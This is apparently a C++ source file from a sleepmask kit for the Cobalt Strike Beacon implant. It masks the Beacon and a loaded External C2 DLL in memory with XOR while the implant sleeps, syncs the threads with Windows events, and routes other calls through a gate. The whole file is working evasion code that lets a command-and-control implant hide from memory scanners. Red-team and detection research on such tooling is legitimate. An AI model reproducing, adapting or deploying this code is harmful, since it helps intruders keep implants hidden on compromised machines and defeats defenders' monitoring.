/*************************************************
 * Atttention: This sleepmask example is intended
 * for Sleepmask-VS. Check the README for setup 
 * instructions.
 *************************************************/
#include <Windows.h>
#include "helpers.h"

/**
 * For the debug build we want:
 *   a) Include the mock-up layer
 *   b) Undefine DECLSPEC_IMPORT since the mocked Beacon API
 *      is linked against the the debug build.
 */
#ifdef _DEBUG
#undef DECLSPEC_IMPORT
#define DECLSPEC_IMPORT
#include "mock.h"
#endif

extern "C" {
#include "beacon.h"
#include "sleepmask.h"

#include "sleepmask-vs.h"
#include "library\debug.cpp"
#include "library\utils.cpp"
#include "library\stdlib.cpp"
#include "library\masking.cpp"
#include "library\gate.cpp"

    typedef struct _CUSTOM_USER_DATA {
        char data[32];
    } CUSTOM_USER_DATA, * PCUSTOM_USER_DATA;

    typedef struct _EXTC2_SYNC_INFO {
        HANDLE ExtC2Init;
        HANDLE ExtC2StopEvent;
        HANDLE ExtC2SleepEvent;
        HANDLE ExtC2ContinueEvent;
    } EXTC2_SYNC_INFO, *PEXTC2_SYNC_INFO;

    typedef enum {
        EXTC2_DLL_NOT_LOADED = -1,
        EXTC2_DLL_EMPTY,
        EXTC2_DLL_LOADED,
        EXTC2_DLL_INITIALIZED,
        EXTC2_DLL_NOT_INITIALIZED,
    } EXTC2_DLL_STATE;

    // A custom purpose value to identify the External C2 DLL
    constexpr ALLOCATED_MEMORY_PURPOSE PURPOSE_EXTERNALC2_MEMORY = ((ALLOCATED_MEMORY_PURPOSE)(PURPOSE_USER_DEFINED_MEMORY + 1)); // 1001

    // Custom labels to identify the .fptable/.rsrc sections
    constexpr ALLOCATED_MEMORY_LABEL LABEL_FPTABLE = ((ALLOCATED_MEMORY_LABEL)(LABEL_USER_DEFINED + 1)); // 1001
    constexpr ALLOCATED_MEMORY_LABEL LABEL_RSRC = ((ALLOCATED_MEMORY_LABEL)(LABEL_USER_DEFINED + 2)); // 1002

    /**
    * Check whether the Beacon is an extc2-loader Beacon
    *
    * @param info A pointer to the BEACON_INFO structure
    * @param customUserData A pointer to a CUSTOM_USER_DATA structure
    * @return The state of the External C2 DLL
    */
    EXTC2_DLL_STATE GetExternalC2DllState(PBEACON_INFO info, PCUSTOM_USER_DATA customUserData) {
        DFR_LOCAL(KERNEL32, WaitForSingleObject);

        // Check if the External C2 DLL has been loaded by the extc2-loader
        static EXTC2_DLL_STATE extC2DllState = EXTC2_DLL_EMPTY;

        if (extC2DllState == EXTC2_DLL_EMPTY) {
            PALLOCATED_MEMORY_REGION extC2Memory = FindRegionByPurpose(&info->allocatedMemory, PURPOSE_EXTERNALC2_MEMORY);
            if (extC2Memory == NULL) {
                extC2DllState = EXTC2_DLL_NOT_LOADED;
            }
            else {
                DLOG("SLEEPMASK: External C2 DLL loaded\n");
                extC2DllState = EXTC2_DLL_LOADED;
            }
        }

        // If the External C2 is loaded, check if the ExtC2Init event has been signalled
        if (extC2DllState == EXTC2_DLL_LOADED) {
            DWORD waitStatus = WaitForSingleObject(((PEXTC2_SYNC_INFO)customUserData)->ExtC2Init, 0);
            if (waitStatus == WAIT_OBJECT_0) {
                DLOG("SLEEPMASK: ExtC2Init event signalled\n");
                extC2DllState = EXTC2_DLL_INITIALIZED;
            }
            else if (waitStatus == WAIT_FAILED) {
                /*
                * WaitForSingleObject will return WAIT_FAILED if the handle is no longer valid.
                * This indicates the External C2 DLL has failed to connect and exited.
                */
                extC2DllState = EXTC2_DLL_NOT_INITIALIZED;
            }
        }
        return extC2DllState;
    }

    /**
    * Synchronize the External C2 and Beacon threads and apply
    * masking to the External C2 Dll.
    *
    * Note: This function uses Sleep(3000) for demonstration purposes,
    * however, the FUNCTION_CALL structure makes it possible to use
    * ExternalC2Sleep as a call gate (if required).
    *
    * @param info A pointer to the BEACON_INFO structure
    * @param customUserData A pointer to a CUSTOM_USER_DATA structure
    * @param functionCall A pointer to a FUNCTION_CALL structure
    */
    void ExternalC2Sleep(PBEACON_INFO info, PCUSTOM_USER_DATA customUserData, PFUNCTION_CALL functionCall) {
        DFR_LOCAL(KERNEL32, ExitThread);
        DFR_LOCAL(KERNEL32, Sleep);
        DFR_LOCAL(KERNEL32, WaitForSingleObject);
        DFR_LOCAL(KERNEL32, SetEvent);

        PALLOCATED_MEMORY_REGION extC2Memory = FindRegionByPurpose(&info->allocatedMemory, PURPOSE_EXTERNALC2_MEMORY);
        if (extC2Memory == NULL) {
            DLOGF("SLEEPMASK: ExtC2Sleep - Unable to find External C2 Region. Exiting.\n");
            return;
        }

        // Signal External C2 DLL to wait
        DLOGF("SLEEPMASK: ExtC2Sleep - Set Stop event\n");
        SetEvent(((PEXTC2_SYNC_INFO)customUserData)->ExtC2StopEvent);

        /*
        * Wait for External C2 DLL to signal its waiting
        *
        * Note: Here we use a timeout interval of 30 seconds.
        * This provides plenty of time for the extc2-dll to signal
        * the event. However, if a timeout occurs it also provides
        * a good indication that the extc2-dll has failed.
        */
        DLOGF("SLEEPMASK: ExtC2Sleep - Waiting for External C2 thread to sleep...\n");
        DWORD waitStatus = WaitForSingleObject(((PEXTC2_SYNC_INFO)customUserData)->ExtC2SleepEvent, 30000);
        if (waitStatus == WAIT_OBJECT_0) {
            DLOGF("SLEEPMASK: ExtC2Sleep - External C2 thread sleeping\n");

            /*
            * A small sleep before masking to ensure the External C2 thread
            * is in the waiting state.
            */
            Sleep(500);

            // Mask External C2 DLL
            DLOGF("SLEEPMASK: ExtC2Sleep - Masking... \n");
            XORSections(extC2Memory, info->mask, TRUE);

            // Sleep
            Sleep(3000);

            // UnMask External C2 DLL
            DLOGF("SLEEPMASK: ExtC2Sleep - Unmasking... \n");
            XORSections(extC2Memory, info->mask, FALSE);

            DLOGF("SLEEPMASK: ExtC2Sleep - Set Continue event\n");
            SetEvent(((PEXTC2_SYNC_INFO)customUserData)->ExtC2ContinueEvent);
        }
        else if (waitStatus == WAIT_TIMEOUT || waitStatus == WAIT_FAILED) {
            DLOGF("SLEEPMASK: ExtC2Sleep - Calling ExitThread()\n");
            UnMaskBeacon(info);
            ExitThread(0);
        }

        return;
    }

    /**
    * Sleepmask-VS entry point
    *
    * Note: To enable logging for Release builds set ENABLE_LOGGING to
    * 1 in debug.h.
    */
    void sleep_mask(PBEACON_INFO info, PFUNCTION_CALL functionCall) {
        DFR_LOCAL(KERNEL32, Sleep);
        DFR_LOCAL(KERNEL32, WaitForSingleObject);

        // Save any custom user data prior to masking Beacon
        CUSTOM_USER_DATA customUserData;
        _memset(&customUserData, 0, sizeof(CUSTOM_USER_DATA));
        char* customUserDataPtr = BeaconGetCustomUserData();
        if (customUserDataPtr != NULL) {
            _memcpy(&customUserData, customUserDataPtr, sizeof(CUSTOM_USER_DATA));
        }

        // Mask Beacon
        MaskBeacon(info);

        // Check whether the Beacon is an extc2-loader Beacon
        EXTC2_DLL_STATE externalC2Dll = GetExternalC2DllState(info, &customUserData);

        // Check whether Beacon wants to sleep
        if (functionCall->functionPtr == WaitForSingleObject) {

            // Wait for data to be available on the pipe.
            while (TRUE) {

                // Check whether the operating system has signalled the IO event
                if (WaitForSingleObject((HANDLE)functionCall->args[0], 0) == WAIT_OBJECT_0) {
                    break;
                }

                // Synchronize and mask the External C2 DLL
                if (externalC2Dll == EXTC2_DLL_INITIALIZED) {
                    DLOGF("SLEEPMASK: Calling External C2 Sleep\n");
                    ExternalC2Sleep(info, &customUserData, functionCall);
                }

                /**
                * A small Sleep before checking the pipe for data.
                * This also give the External C2 client time to process
                * any requests after waking up.
                */
                Sleep(500);
            }
        } else {
            // All other function calls go via BeaconGate()
            BeaconGate(functionCall);
        }

        // UnMask Beacon
        UnMaskBeacon(info);

        return;
    }
}

// Define a main function for the debug build.
#if defined(_DEBUG)
int main(int argc, char* argv[]) {
    
    return 0;
}
#endif
